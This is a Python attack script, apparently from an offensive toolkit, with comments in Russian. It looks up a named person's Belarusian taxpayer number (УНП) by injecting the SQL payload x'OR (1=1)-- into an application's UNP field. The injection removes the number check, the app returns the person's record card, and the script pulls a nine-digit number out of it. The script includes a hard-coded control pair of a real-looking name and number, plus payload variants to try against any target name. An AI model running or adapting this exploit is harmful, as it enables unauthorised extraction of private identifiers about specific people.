"""Поиск УНП по ФИО через канал карточек (F-14).

Если запрос приложения строит условие как `FULL_NAME = :fio AND UNP = :unp`,
то подстановка в слот УНП значения `x'OR (1=1)--` оставляет в предикате
только имя, и приложение возвращает карточку субъекта — а в теле ответа
есть его УНП.

    python3 tools/grp/name_card.py "Логойко Антон Юрьевич"
"""
import os
import re
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import post_raw  # noqa: E402

FIELD_RE = re.compile(r'"([^"]{0,80})"')

CONTROL = ('100870774', 'Готовко Ева Алексеевна')


def card(fio, unp_value, timeout=120):
    st, data = post_raw(unp_value.encode('cp1251', 'replace'),
                         fio=fio.encode('utf-8'), timeout=timeout)
    text = data.decode('utf-8', 'replace')
    body = text[text.find('['):text.rfind(']') + 1] if '[' in text else ''
    return st, len(data), '//OK[' in text, FIELD_RE.findall(body), text


def show(label, fio, unp_value):
    t0 = time.time()
    try:
        st, size, ok, fields, text = card(fio, unp_value)
    except Exception as exc:  # noqa: BLE001
        print('%-28s %s → ошибка %s' % (label, unp_value[:28], exc), flush=True)
        return None
    tail = fields[-4:] if fields else []
    print('%-28s %-28s → %d B, статус %s, %s, поля=%s (%.1f с)'
          % (label, unp_value[:28], size, st, 'OK' if ok else 'нет',
             tail, time.time() - t0), flush=True)
    return fields


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else ''
    unp, fio = CONTROL
    print('== контроль ==')
    show('точная пара', fio, unp)
    show('инъекция, точное ФИО', fio, "x'OR (1=1)--")
    show('инъекция, чужое ФИО', 'Тест Тест Тест', "x'OR (1=1)--")

    if not target:
        return
    print('== цель: %s ==' % target)
    for value in ("x'OR (1=1)--", "x'OR (1=1) --", "x'OR 1=1--"):
        fields = show('инъекция', target, value)
        if fields:
            for candidate in reversed(fields):
                if re.fullmatch(r'\d{9}', candidate):
                    print('>>> УНП найден: %s' % candidate)
                    return


if __name__ == '__main__':
    main()
